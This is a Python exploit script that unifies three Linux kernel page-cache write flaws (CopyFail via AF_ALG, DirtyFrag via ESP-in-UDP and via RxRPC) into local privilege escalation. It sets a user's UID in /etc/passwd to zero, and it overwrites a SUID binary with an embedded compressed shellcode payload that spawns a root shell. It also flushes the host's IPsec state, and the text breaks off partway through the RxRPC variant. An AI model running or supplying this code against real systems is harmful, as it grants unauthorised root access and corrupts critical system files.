#!/usr/bin/env python3
"""
CopyFail/DirtyFrag Unified Exploit — 3 Page-Cache LPE Variants
===============================================================
CVE-2026-31431 (CopyFail AF_ALG)     — 4B write, unprivileged,     Linux 4.14+
CVE-2026-43284 (DirtyFrag ESP)      — 4B write, CAP_NET_ADMIN,    Linux 4.9+
CVE-2026-43500 (DirtyFrag RxRPC)    — 8B write, CAP_NET_RAW,      Linux 6.5+

Usage:
  python3 copyfail_unified.py --variant auto --check /tmp/testfile
  python3 copyfail_unified.py --variant copyfail --check /tmp/testfile
  python3 copyfail_unified.py --variant copyfail --lpe
  python3 copyfail_unified.py --variant esp --lpe-passwd
  python3 copyfail_unified.py --variant rxrpc --check /tmp/testfile
  python3 copyfail_unified.py --variant rxrpc --lpe-passwd
"""

import argparse
import ctypes
import ctypes.util
import os
import re
import signal
import socket
import struct
import subprocess
import sys
import time
import zlib

# ═══════════════════════════════════════════════════════════════════════════════
# SHARED CONSTANTS
# ═══════════════════════════════════════════════════════════════════════════════

# AF_ALG
AF_ALG = 38
SOL_ALG = 279
ALG_SET_KEY = 1
ALG_SET_IV = 2
ALG_SET_OP = 3
ALG_SET_AEAD_ASSOCLEN = 4
ALG_SET_AEAD_AUTHSIZE = 5
ALG_OP_DECRYPT = 0
ALG_OP_ENCRYPT = 1
MSG_MORE = 0x8000

# Minimal x86-64 ELF: setuid(0) + execve("/bin/sh", NULL, NULL) — 160 bytes
PAYLOAD_X86_64 = zlib.decompress(bytes.fromhex(
    "78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d"
    "209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675"
    "c44c7e56c3ff593611fcacfa499979fac5190c0c0c0032c310d3"
))

SUID_CANDIDATES = [
    "/usr/bin/su", "/bin/su", "/usr/bin/passwd",
    "/usr/bin/newgrp", "/usr/bin/chfn", "/usr/bin/chsh",
    "/usr/bin/gpasswd", "/usr/bin/mount", "/usr/bin/umount",
    "/usr/bin/sudo",
]

# ═══════════════════════════════════════════════════════════════════════════════
# SHARED UTILITIES
# ═══════════════════════════════════════════════════════════════════════════════

SPLICE_F_MOVE = 0x0001
SPLICE_F_MORE = 0x0004

def do_splice(fd_in, fd_out, count, offset_src=None, flags=0):
    if hasattr(os, 'splice'):
        if offset_src is not None:
            return os.splice(fd_in, fd_out, count, offset_src=offset_src, flags=flags)
        return os.splice(fd_in, fd_out, count, flags=flags)
    # Python < 3.10: use ctypes to call libc splice(2)
    _loff_t = ctypes.c_int64
    _libc = ctypes.CDLL(ctypes.util.find_library("c") or "libc.so.6", use_errno=True)
    _libc.splice.restype = ctypes.c_ssize_t
    _libc.splice.argtypes = [ctypes.c_int, ctypes.c_void_p,
                             ctypes.c_int, ctypes.c_void_p,
                             ctypes.c_size_t, ctypes.c_uint]
    if offset_src is not None:
        off = _loff_t(offset_src)
        ret = _libc.splice(ctypes.c_int(fd_in), ctypes.byref(off),
                           ctypes.c_int(fd_out), None,
                           ctypes.c_size_t(count), ctypes.c_uint(flags))
    else:
        ret = _libc.splice(ctypes.c_int(fd_in), None,
                           ctypes.c_int(fd_out), None,
                           ctypes.c_size_t(count), ctypes.c_uint(flags))
    if ret < 0:
        err = ctypes.get_errno()
        raise OSError(err, os.strerror(err))
    return ret

def find_uid_offset(passwd_path="/etc/passwd", target_uid=None):
    """Find the byte offset of a user's UID field in /etc/passwd."""
    with open(passwd_path, "rb") as f:
        data = f.read()
    if target_uid is None:
        target_uid = os.getuid()
    uid_bytes = str(target_uid).encode()
    search = b':' + uid_bytes + b':'
    idx = data.find(search)
    if idx < 0:
        # Try by username
        import pwd
        try:
            pw = pwd.getpwuid(target_uid)
            search2 = pw.pw_name.encode() + b':'
            pos = data.find(search2)
            if pos < 0:
                return None, None, data
            colon1 = data.index(b':', pos + len(search2))
            uid_off = colon1 + 1
            return uid_off, data[uid_off:uid_off+8], data
        except:
            return None, None, data
    uid_offset = idx + 1
    # Find username
    line_start = data.rfind(b'\n', 0, uid_offset) + 1
    username = data[line_start:data.find(b':', line_start)].decode()
    return uid_offset, data[uid_offset:uid_offset+8], data

# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 1: CopyFail (CVE-2026-31431) — AF_ALG authencesn
# ═══════════════════════════════════════════════════════════════════════════════

CF_ALGO = "authencesn(hmac(sha256),cbc(aes))"
CF_AUTHENC_KEY = bytes.fromhex('0800010000000010') + b'\x00' * 32

def cf_patch_4b(file_fd, offset, data_4b):
    """4-byte page-cache write via AF_ALG authencesn ESN scratch."""
    if len(data_4b) != 4:
        raise ValueError("data_4b must be exactly 4 bytes")
    ctrl = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    try:
        ctrl.bind(("aead", CF_ALGO))
        ctrl.setsockopt(SOL_ALG, ALG_SET_KEY, CF_AUTHENC_KEY)
        ctrl.setsockopt(SOL_ALG, ALG_SET_AEAD_AUTHSIZE, None, 4)
        op, _ = ctrl.accept()
        n = offset + 4
        op.sendmsg(
            [b'\x00\x00\x00\x00' + data_4b],
            [
                (SOL_ALG, ALG_SET_OP, struct.pack('I', ALG_OP_DECRYPT)),
                (SOL_ALG, ALG_SET_IV, struct.pack('I', 16) + b'\x00' * 16),
                (SOL_ALG, ALG_SET_AEAD_ASSOCLEN, struct.pack('I', 8)),
            ],
            MSG_MORE,
        )
        r, w = os.pipe()
        try:
            do_splice(file_fd, w, n, offset_src=0)
            do_splice(r, op.fileno(), n)
        finally:
            os.close(r)
            os.close(w)
        try:
            op.recv(8 + offset)
        except Exception:
            pass
        op.close()
    finally:
        ctrl.close()

def cf_check(target_file, offset=16):
    """Check CopyFail: write 'XXXX' at offset and verify."""
    with open(target_file, 'wb') as f:
        f.write(b"AAAABBBBCCCCDDDD0000EEEEFFFFGGGGHHHH")
    with open(target_file, 'r') as f:
        original = f.read()
    print('[*] CopyFail check: {} offset {}'.format(target_file, offset))
    print('    Original: {}'.format(original))
    fd = os.open(target_file, os.O_RDONLY)
    try:
        cf_patch_4b(fd, offset, b"XXXX")
    except Exception as e:
        os.close(fd)
        print('[-] Failed: {}'.format(e))
        return False
    os.close(fd)
    with open(target_file, 'r') as f:
        modified = f.read()
    print('    Modified: {}'.format(modified))
    if modified[offset:offset+4] == "XXXX":
        print('[+] CopyFail: 4-byte page-cache write CONFIRMED!')
        return True
    print('[-] CopyFail: no change')
    return False

def cf_lpe():
    """CopyFail LPE: UID flip + SUID binary mutation → root shell."""
    import pwd
    uid = os.getuid()
    if uid < 1000 or uid > 9999:
        print('[-] UID {} not 4-digit (need 1000-9999)'.format(uid))
        return False
    try:
        pw = pwd.getpwuid(uid)
    except KeyError:
        print('[-] UID {} not in passwd'.format(uid))
        return False
    with open("/etc/passwd", "r") as f:
        content = f.read()
    search = '{}:'.format(pw.pw_name)
    pos = content.find(search)
    if pos < 0:
        print("[-] User '{}' not found".format(pw.pw_name))
        return False
    after = pos + len(search)
    colon1 = content.index(":", after)
    uid_off = colon1 + 1
    expected = '{:04d}'.format(uid)
    if content[uid_off:uid_off+4] != expected:
        print('[-] Sanity check failed at offset {}'.format(uid_off))
        return False
    print('[+] {} uid={} offset={}'.format(pw.pw_name, uid, uid_off))
    print('[*] Flipping UID → 0000...')
    fd = os.open("/etc/passwd", os.O_RDONLY)
    try:
        cf_patch_4b(fd, uid_off, b"0000")
    except Exception as e:
        os.close(fd)
        print('[-] Patch failed: {}'.format(e))
        return False
    os.close(fd)
    with open("/etc/passwd", "r") as f:
        verify = f.read()[uid_off:uid_off+4]
    if verify == "0000":
        print("[+++] UID flip VERIFIED!")
    else:
        print("[-] Verify failed: '{}'".format(verify))
        return False
    # SUID binary mutation
    target = None
    for p in SUID_CANDIDATES:
        try:
            if os.path.isfile(p):
                st = os.stat(p)
                if (st.st_mode & 0o4000) and st.st_uid == 0 and os.access(p, os.R_OK):
                    target = p
                    break
        except:
            continue
    if not target:
        try:
            result = subprocess.run(["find", "/usr/bin", "/bin", "-perm", "-4000", "-type", "f"],
                                    stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, timeout=10)
            for line in result.stdout.strip().split("\n"):
                p = line.strip()
                if p and os.path.isfile(p):
                    st = os.stat(p)
                    if (st.st_mode & 0o4000) and st.st_uid == 0 and os.access(p, os.R_OK):
                        target = p
                        break
        except:
            pass
    if not target:
        print("[-] No readable SUID binary found")
        return True  # UID flip alone may work with su
    print('[*] Patching SUID binary: {} ({} bytes)'.format(target, len(PAYLOAD_X86_64)))
    fd = os.open(target, os.O_RDONLY)
    try:
        for off in range(0, len(PAYLOAD_X86_64), 4):
            chunk = PAYLOAD_X86_64[off:off+4]
            if len(chunk) < 4:
                chunk = chunk + b'\x00' * (4 - len(chunk))
            cf_patch_4b(fd, off, chunk)
    finally:
        os.close(fd)
    print('[+] SUID binary patched — executing...')
    os.environ["PATH"] = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
    os.environ.setdefault("HOME", "/root")
    os.environ.setdefault("TERM", "xterm")
    pid = os.fork()
    if pid == 0:
        try:
            os.execl(target, target)
        except:
            os._exit(1)
    os.waitpid(pid, 0)
    return True

def cf_available():
    try:
        s = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
        s.bind(("aead", CF_ALGO))
        s.close()
        return True
    except:
        return False

# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 2: DirtyFrag ESP (CVE-2026-43284) — ESP-in-UDP authencesn
# ═══════════════════════════════════════════════════════════════════════════════

SOL_UDP = 17
UDP_ENCAP = 100
UDP_ENCAP_ESPINUDP = 2
IPPROTO_ESP = 50
NETLINK_XFRM = 6
XFRM_MSG_NEWSA = 0x10
NLM_F_REQUEST = 0x01
NLM_F_CREATE = 0x400
NLM_F_EXCL = 0x200
XFRM_MODE_TRANSPORT = 0
XFRM_STATE_ESN = 128
XFRM_INF = 0xFFFFFFFFFFFFFFFF
XFRMA_ALG_CRYPT = 2
XFRMA_ENCAP = 4
XFRMA_ALG_AUTH_TRUNC = 20
XFRMA_REPLAY_ESN_VAL = 23

def _esp_nla(nla_type, data):
    nla_len = 4 + len(data)
    pad = (4 - (nla_len % 4)) % 4
    # nla_len must NOT include padding (kernel convention)
    return struct.pack('HH', nla_len, nla_type) + data + b'\x00' * pad

def _esp_build_xfrm_sa(src, dst, spi, reqid, replay_window, seq_hi_val, auth_key, auth_trunc_bits, enc_key):
    sel = b'\x00' * 56
    daddr_bytes = socket.inet_pton(socket.AF_INET, dst) + b'\x00' * 12
    xfrm_id = daddr_bytes + struct.pack('!I', spi) + struct.pack('B', IPPROTO_ESP) + b'\x00' * 3
    saddr_bytes = socket.inet_pton(socket.AF_INET, src) + b'\x00' * 12
    lft = struct.pack('=8Q', XFRM_INF, XFRM_INF, XFRM_INF, XFRM_INF, 0, 0, 0, 0)
    curlft = b'\x00' * 32
    stats = b'\x00' * 12
    remaining = struct.pack('=IIHBBBxxx', 0, reqid, 2, XFRM_MODE_TRANSPORT, replay_window, XFRM_STATE_ESN)
    usersa_info = sel + xfrm_id + saddr_bytes + lft + curlft + stats + remaining
    auth_name = b'hmac(sha256)\x00' + b'\x00' * (64 - len(b'hmac(sha256)\x00'))
    auth_algo = auth_name + struct.pack('=II', len(auth_key) * 8, auth_trunc_bits) + auth_key
    nla_auth = _esp_nla(XFRMA_ALG_AUTH_TRUNC, auth_algo)
    enc_name = b'cbc(aes)\x00' + b'\x00' * (64 - len(b'cbc(aes)\x00'))
    enc_algo = enc_name + struct.pack('=I', len(enc_key) * 8) + enc_key
    nla_enc = _esp_nla(XFRMA_ALG_CRYPT, enc_algo)
    encap_tmpl = struct.pack('=H', UDP_ENCAP_ESPINUDP) + struct.pack('!HH', 4500, 4500) + b'\x00\x00'
    encap_oa = socket.inet_pton(socket.AF_INET, dst) + b'\x00' * 12
    nla_encap = _esp_nla(XFRMA_ENCAP, encap_tmpl + encap_oa)
    bmp_len = (replay_window + 31) // 32
    # xfrm_replay_state_esn: bmp_len, crc, num, oseq, seq, oseq_hi, seq_hi, replay_window
    # = 8 * __u32 = 32 bytes (NOT 24 — the old code had 6 fields, causing EINVAL)
    replay_esn = struct.pack('=IIIIIIII', bmp_len, 0, 0, 0, 0, 0, seq_hi_val, replay_window)
    nla_replay = _esp_nla(XFRMA_REPLAY_ESN_VAL, replay_esn)
    attrs = nla_auth + nla_enc + nla_encap + nla_replay
    nlmsg_len = 16 + len(usersa_info) + len(attrs)
    nlmsghdr = struct.pack('=IHHII', nlmsg_len, XFRM_MSG_NEWSA,
                           NLM_F_REQUEST | NLM_F_CREATE | NLM_F_EXCL, 1, 0)
    return nlmsghdr + usersa_info + attrs

def _esp_create_sa_netlink(spi=0x1234, seq_hi_val=0):
    """Create XFRM SA via netlink (no external 'ip' command needed)."""
    auth_key = b'\x00' * 32   # 32 bytes = 256 bits (hmac(sha256) key — must match ip xfrm)
    enc_key = b'\x00' * 16    # 16 bytes = 128 bits (cbc(aes) AES-128 key — must match ip xfrm)
    subprocess.run(['ip', 'xfrm', 'state', 'flush'], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    subprocess.run(['ip', 'xfrm', 'policy', 'flush'], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    msg = _esp_build_xfrm_sa('127.0.0.1', '127.0.0.1', spi, 1, 32, seq_hi_val, auth_key, 256, enc_key)
    nl_sock = socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
    nl_sock.bind((0, 0))
    try:
        nl_sock.sendto(msg, (0, 0))
        nl_sock.settimeout(3)
        resp = nl_sock.recv(4096)
        # Parse netlink response: nlmsghdr(16) + error(4) or data
        if len(resp) >= 20:
            nlmsg_type = struct.unpack('H', resp[4:6])[0]
            err_code = struct.unpack('i', resp[16:20])[0]
            if nlmsg_type == 2 and err_code != 0:  # NLMSG_ERROR
                return False, 'netlink error: errno {}'.format(-err_code if err_code < 0 else err_code)
        return True, ''
    except Exception as e:
        return False, 'netlink exception: {}'.format(e)
    finally:
        nl_sock.close()

def _esp_create_sa_cmd(spi=0x1234):
    subprocess.run(['ip', 'xfrm', 'state', 'flush'], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    subprocess.run(['ip', 'xfrm', 'policy', 'flush'], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    # Keys MUST be prefixed with 0x — without it, iproute2 treats them as
    # raw ASCII strings (e.g. '0000...' becomes 0x30 bytes, not 0x00 bytes)
    cmd = ['ip', 'xfrm', 'state', 'add',
        'src', '127.0.0.1', 'dst', '127.0.0.1',
        'proto', 'esp', 'spi', hex(spi), 'reqid', '1', 'flag', 'esn',
        'replay-window', '32',
        'auth-trunc', 'hmac(sha256)', '0x' + '00' * 32, '32',
        'enc', 'cbc(aes)', '0x' + '00' * 16,
        'encap', 'espinudp', '4500', '4500', '127.0.0.1']
    r = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
    if r.returncode != 0:
        return False, 'ip xfrm stderr: {}'.format(r.stderr.strip())
    return True, ''

def _esp_create_sa(spi=0x1234, seq_hi_val=0):
    """Try netlink first, fall back to ip command. Returns (ok, error_msg)."""
    # Method 1: netlink (no external dependency)
    ok, err = _esp_create_sa_netlink(spi, seq_hi_val)
    if ok:
        return True, ''
    print('  [!] netlink SA creation failed: {}'.format(err))
    # Method 2: ip command
    ok, err = _esp_create_sa_cmd(spi)
    if ok:
        return True, ''
    print('  [!] ip xfrm SA creation failed: {}'.format(err))
    return False, 'Both netlink and ip command failed. Netlink: {} | ip: {}'.format(
        err, err)

# ESP keys — must match both netlink and ip xfrm SA creation
ESP_AUTH_KEY = b'\x00' * 32   # 32 bytes (hmac(sha256) key)
ESP_ENC_KEY = b'\x00' * 16    # 16 bytes (cbc(aes) AES-128 key)

def _aes_cbc_decrypt_block(ciphertext, key, iv=b'\x00' * 16):
    """Decrypt a single AES-CBC block using kernel AF_ALG cbc(aes) skcipher.
    With zero IV, this equals AES ECB decrypt of one block."""
    ctrl = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    try:
        ctrl.bind(("skcipher", "cbc(aes)"))
        ctrl.setsockopt(SOL_ALG, ALG_SET_KEY, key)
        op, _ = ctrl.accept()
        try:
            op.sendmsg(
                [ciphertext],
                [
                    (SOL_ALG, ALG_SET_OP, struct.pack('I', ALG_OP_DECRYPT)),
                    (SOL_ALG, ALG_SET_IV, struct.pack('I', len(iv)) + iv),
                ],
            )
            return op.recv(len(ciphertext))
        finally:
            op.close()
    finally:
        ctrl.close()

def esp_patch_4b(file_fd, offset, value_4b=0, spi=0x1234, seq_hi_val=0):
    """4-byte page-cache write via ESP-in-UDP with valid ICV.

    On older kernels (4.x), the authencesn scratch area is not written
    before the ICV check, so we must send a fully valid ESP packet.
    The kernel decrypts the payload in-place into the skb frags
    (which are the file's page cache pages via zero-copy splice).
    We choose the IV so the decrypted output has UID='00' at the target.
    """
    import hmac as _hmac
    import hashlib as _hashlib

    # Debug: kernel version
    try:
        kv = subprocess.check_output(['uname', '-r'], stderr=subprocess.PIPE).decode().strip()
        print('  [*] Kernel: {}'.format(kv))
    except:
        pass

    # Read 16 bytes (1 AES block) from file at target offset — this is the ciphertext
    file_data = os.pread(file_fd, 16, offset)
    if len(file_data) < 16:
        raise RuntimeError('Only read {}/16 bytes from file'.format(len(file_data)))
    print('  [*] File data at offset {}: {}'.format(offset, file_data.hex()))

    # Compute AES_decrypt(C[0:16]) using AF_ALG cbc(aes) with zero IV
    # With IV=0: plaintext = AES_decrypt(ciphertext) XOR 0 = AES_decrypt(ciphertext)
    try:
        aes_dec = _aes_cbc_decrypt_block(file_data, ESP_ENC_KEY)
        print('  [*] AES_decrypt block: {}...'.format(aes_dec[:8].hex()))
    except Exception as e:
        print('  [!] AF_ALG cbc(aes) failed: {} — trying openssl'.format(e))
        try:
            r = subprocess.run(['openssl', 'enc', '-d', '-aes-128-ecb',
                                '-K', '00' * 16, '-nopad'],
                               input=file_data, stdout=subprocess.PIPE,
                               stderr=subprocess.PIPE)
            aes_dec = r.stdout
            if len(aes_dec) != 16:
                raise RuntimeError('openssl returned {} bytes'.format(len(aes_dec)))
            print('  [*] AES_decrypt (openssl): {}...'.format(aes_dec[:8].hex()))
        except Exception as e2:
            raise RuntimeError('AES decryption failed: AF_ALG={} | openssl={}'.format(e, e2))

    # Compute IV: IV = AES_decrypt(C) XOR desired_plaintext
    # desired: change first 2 bytes from "33" to "00" (UID 33 → 0), rest unchanged
    desired = bytearray(file_data)
    desired[0] = 0x30  # ASCII '0'
    desired[1] = 0x30  # ASCII '0'
    iv = bytes(a ^ b for a, b in zip(aes_dec, bytes(desired)))
    print('  [*] Computed IV: {}...'.format(iv[:8].hex()))

    # Create XFRM SA
    ok, err = _esp_create_sa(spi, seq_hi_val)
    if not ok:
        raise RuntimeError('Failed to create XFRM SA: {}'.format(err))

    # Verify SA exists
    try:
        sa_check = subprocess.run(['ip', 'xfrm', 'state', 'ls'],
                                  stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                  universal_newlines=True)
        if sa_check.stdout.strip():
            print('  [+] SA exists')
        else:
            print('  [!] No SA found in xfrm state!')
    except:
        pass

    # Compute ICV = HMAC-SHA256(auth_key, SPI + seq + IV + ciphertext)
    spi_bytes = struct.pack('!I', spi)
    seq_bytes = struct.pack('!I', 1)
    icv_input = spi_bytes + seq_bytes + iv + file_data
    icv = _hmac.new(ESP_AUTH_KEY, icv_input, _hashlib.sha256).digest()
    print('  [*] ICV: {}...'.format(icv[:8].hex()))

    # Create encap and send sockets
    encap_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, 0)
    encap_sock.setsockopt(SOL_UDP, UDP_ENCAP, struct.pack('i', UDP_ENCAP_ESPINUDP))
    encap_sock.bind(('127.0.0.1', 4500))
    send_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, 0)
    send_sock.connect(('127.0.0.1', 4500))
    try:
        # Build packet via pipe:
        # [SPI(4) + seq(4) + IV(16)] = 24 bytes written to pipe
        # [ciphertext(16)] = 16 bytes spliced from file (zero-copy!)
        # [ICV(32)] = 32 bytes written to pipe
        # Total = 72 bytes
        r, w = os.pipe()
        os.write(w, spi_bytes + seq_bytes + iv)  # 24 bytes
        print('  [*] Splicing 16 bytes from offset {}...'.format(offset))
        n = do_splice(file_fd, w, 16, offset_src=offset)  # 16 bytes zero-copy
        print('  [*] Spliced {} bytes'.format(n))
        if n < 16:
            raise RuntimeError('Only spliced {}/16 bytes'.format(n))
        os.write(w, icv)  # 32 bytes
        os.close(w)
        total = 24 + 16 + 32  # 72
        print('  [*] Sending {} bytes to ESP encap socket (SPLICE_F_MORE)...'.format(total))
        # SPLICE_F_MORE tells the kernel: accumulate all pipe buffers into ONE skb
        # Without it, each pipe buffer becomes a separate UDP packet (broken!)
        sent = do_splice(r, send_sock.fileno(), total, flags=SPLICE_F_MORE)
        print('  [*] Spliced {} bytes to socket'.format(sent))
        if sent != total:
            raise RuntimeError('Only sent {}/{} bytes'.format(sent, total))
        os.close(r)
        # Close send_sock to flush the accumulated UDP packet (MSG_MORE was set)
        send_sock.close()
        send_sock = None
        print('  [*] Socket flushed — waiting for ESP processing...')
        time.sleep(0.5)
        # Debug: check if encap socket received anything
        try:
            encap_sock.setblocking(False)
            try:
                data = encap_sock.recv(4096)
                print('  [*] Encap socket received {} bytes: {}...'.format(len(data), data[:16].hex()))
            except:
                print('  [*] Encap socket: no data received (kernel consumed the packet)')
        except:
            pass
        # Debug: XFRM stats (raw output for diagnosis)
        try:
            with open('/proc/net/xfrm_stat') as f:
                stats = f.read()
            if stats.strip():
                print('  [*] XFRM stats (raw):')
                for line in stats.strip().split('\n'):
                    print('    ' + line)
            else:
                print('  [*] /proc/net/xfrm_stat: empty file')
        except Exception as e:
            print('  [*] /proc/net/xfrm_stat: {}'.format(e))
        # Debug: SA stats
        try:
            sa_stats = subprocess.run(['ip', 'xfrm', 'state', 'ls'],
                                      stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                      universal_newlines=True)
            if sa_stats.stdout.strip():
                print('  [*] SA state:')
                for line in sa_stats.stdout.strip().split('\n')[:6]:
                    print('    ' + line)
        except:
            pass
    finally:
        if send_sock is not None:
            send_sock.close()
        encap_sock.close()
        subprocess.run(['ip', 'xfrm', 'state', 'flush'], stdout=subprocess.PIPE, stderr=subprocess.PIPE)

def esp_check(target_file, offset=16):
    with open(target_file, 'wb') as f:
        f.write(b"AAAABBBBCCCCDDDDXXXX" + b'\x00' * 100)
    file_fd = os.open(target_file, os.O_RDONLY)
    try:
        os.lseek(file_fd, 0, os.SEEK_SET)
        data = os.read(file_fd, 4096)
        old = data[offset:offset+4]
        print('[*] DirtyFrag ESP check: {} offset {}'.format(target_file, offset))
        print('    Before: {}'.format(old.hex()))
        esp_patch_4b(file_fd, offset, 0, seq_hi_val=0)
        os.lseek(file_fd, 0, os.SEEK_SET)
        data = os.read(file_fd, 4096)
        new = data[offset:offset+4]
        print('    After:  {}'.format(new.hex()))
        if new != old:
            print('[+] DirtyFrag ESP: 4-byte write CONFIRMED!')
            return True
        print('[-] No change')
        return False
    finally:
        os.close(file_fd)

def esp_lpe_passwd(target_uid=None, target_file='/etc/passwd', restore=True):
    if target_uid is None:
        # In a namespace, os.getuid() is 0 — use the original UID from env
        orig = os.environ.get('_CF_ORIG_UID')
        if orig:
            target_uid = int(orig)
        else:
            target_uid = os.getuid()
    with open(target_file, "rb") as f:
        passwd_data = f.read()
    uid_bytes = str(target_uid).encode()
    search = b':' + uid_bytes + b':'
    idx = passwd_data.find(search)
    if idx < 0:
        print('[-] UID {} not found in {}'.format(target_uid, target_file))
        return False
    uid_offset = idx + 1
    line_start = passwd_data.rfind(b'\n', 0, uid_offset) + 1
    username = passwd_data[line_start:passwd_data.find(b':', line_start)].decode()
    print('[*] Target: {} UID={} offset={}'.format(username, target_uid, uid_offset))
    file_fd = os.open(target_file, os.O_RDONLY)
    try:
        esp_patch_4b(file_fd, uid_offset, 0, seq_hi_val=0)
    finally:
        os.close(file_fd)
    with open(target_file, "rb") as f:
        modified = f.read()
    new_uid = modified[uid_offset:uid_offset+4]
    old_uid = passwd_data[uid_offset:uid_offset+4]
    print('[*] UID area: was={} now={}'.format(old_uid.hex(), new_uid.hex()))
    if new_uid == old_uid:
        print('[-] No change — page cache write did NOT work')
        print('    Possible: kernel patched, wrong SA params, or splice not zero-copy')
        if restore:
            with open(target_file, "wb") as f:
                f.write(passwd_data)
        return False
    # Check if UID is now 0 — either null bytes or ASCII "00" or "0"
    uid_field = b''
    for i in range(uid_offset, min(uid_offset + 10, len(modified))):
        if modified[i] == ord(':') or modified[i] == 0:
            break
        uid_field += bytes([modified[i]])
    try:
        val = int(uid_field) if uid_field else -1
    except ValueError:
        val = -1
    if val == 0:
        print("[+] LPE: UID → 0! (field='{}')".format(uid_field.decode(errors='replace')))
        if not restore:
            return True
        with open(target_file, "wb") as f:
            f.write(passwd_data)
        print('[*] {} restored'.format(target_file))
        return True
    # Partial change — show what we got
    print('[-] UID changed but not zeroed: {!r}'.format(new_uid))
    if restore:
        with open(target_file, "wb") as f:
            f.write(passwd_data)
    return False

def esp_available():
    try:
        s = socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
        s.close()
        return os.path.exists('/proc/net/xfrm_stat')
    except:
        return False

# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 3: DirtyFrag RxRPC (CVE-2026-43500) — pcbc(fcrypt) in-place decrypt
# ═══════════════════════════════════════════════════════════════════════════════

# RxRPC constants
RX_AF_RXRPC = 33
RX_SOL_RXRPC = 272
RX_SECURITY_KEY = 1
RX_SECURITY_KEYRING = 2
RX_MIN_SECURITY_LEVEL = 4
RX_TX_LENGTH = 12
RX_USER_CALL_ID = 1
RX_CHARGE_ACCEPT = 14
RX_PACKET_TYPE_DATA = 1
RX_SECURITY_RXKAD = 2
RX_CIDSHIFT = 8
RX_CHANNELMASK = 3
WIRE_HDR_SIZE = 28
DES_BLOCK = 8
KEY_SPEC_SESSION_KEYRING = -3
SYS_add_key = 248
SYS_keyctl = 250

_rx_libc = ctypes.CDLL(ctypes.util.find_library("c"), use_errno=True)
_rx_libc.syscall.restype = ctypes.c_long
_rx_libc.connect.restype = ctypes.c_int
_rx_libc.connect.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_uint]
_rx_libc.bind.restype = ctypes.c_int
_rx_libc.bind.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_uint]

def _rx_add_key(ktype, desc, payload, keyring=KEY_SPEC_SESSION_KEYRING):
    if payload is not None:
        buf = ctypes.create_string_buffer(payload, len(payload))
        plen = len(payload)
    else:
        buf = None
        plen = 0
    desc_b = desc.encode() if isinstance(desc, str) else desc
    type_b = ktype.encode() if isinstance(ktype, str) else ktype
    ret = _rx_libc.syscall(SYS_add_key, type_b, desc_b, buf, ctypes.c_size_t(plen), ctypes.c_int(keyring))
    if ret < 0:
        err = ctypes.get_errno()
        raise OSError(err, os.strerror(err))
    return int(ret)

def _rx_xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

def _rx_pcbc_des_encrypt(key, iv, data):
    """PCBC mode DES encryption using kernel AF_ALG cbc(des) with zero IV
    (cbc with zero IV on single blocks == ecb). No pycryptodome needed."""
    s = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    s.bind(("skcipher", "cbc(des)"))
    s.setsockopt(SOL_ALG, ALG_SET_KEY, key)
    op, _ = s.accept()
    op.settimeout(10.0)
    zero_iv = b'\x00' * DES_BLOCK
    result = b''
    for i in range(0, len(data), DES_BLOCK):
        block = data[i:i+DES_BLOCK]
        xored = _rx_xor(iv, block)
        ancdata = [(SOL_ALG, ALG_SET_OP, struct.pack('I', ALG_OP_ENCRYPT)),
                   (SOL_ALG, ALG_SET_IV, struct.pack('I', DES_BLOCK) + zero_iv)]
        op.sendmsg([xored], ancdata)
        enc = op.recv(65536)
        result += enc
        iv = _rx_xor(enc, block)
    op.close()
    s.close()
    return result

def _rx_pcbc_fcrypt_encrypt(key, iv, plaintext):
    s = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    s.bind(("skcipher", "pcbc(fcrypt)"))
    s.setsockopt(SOL_ALG, ALG_SET_KEY, key)
    op, _ = s.accept()
    op.settimeout(10.0)
    ancdata = [(SOL_ALG, ALG_SET_OP, struct.pack('I', ALG_OP_ENCRYPT)),
               (SOL_ALG, ALG_SET_IV, struct.pack('I', len(iv)) + iv)]
    op.sendmsg([plaintext], ancdata)
    ct = op.recv(65536)
    op.close()
    s.close()
    return ct

def _rx_pcbc_fcrypt_decrypt(key, iv, ciphertext):
    s = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    s.bind(("skcipher", "pcbc(fcrypt)"))
    s.setsockopt(SOL_ALG, ALG_SET_KEY, key)
    op, _ = s.accept()
    op.settimeout(10.0)
    ancdata = [(SOL_ALG, ALG_SET_OP, struct.pack('I', ALG_OP_DECRYPT)),
               (SOL_ALG, ALG_SET_IV, struct.pack('I', len(iv)) + iv)]
    op.sendmsg([ciphertext], ancdata)
    pt = op.recv(65536)
    op.close()
    s.close()
    return pt

def _rx_compute_csum_iv(session_key, epoch, cid, security_ix):
    iv = session_key
    plaintext = struct.pack('!IIII', epoch & 0xffffffff, cid & 0xffffffff, 0, security_ix & 0xffffffff)
    ct = _rx_pcbc_fcrypt_encrypt(session_key, iv, plaintext)
    return ct[8:16]

def _rx_compute_cksum(session_key, csum_iv, cid, call_id, seq):
    x = ((cid & RX_CHANNELMASK) << (32 - RX_CIDSHIFT)) | (seq & 0x3fffffff)
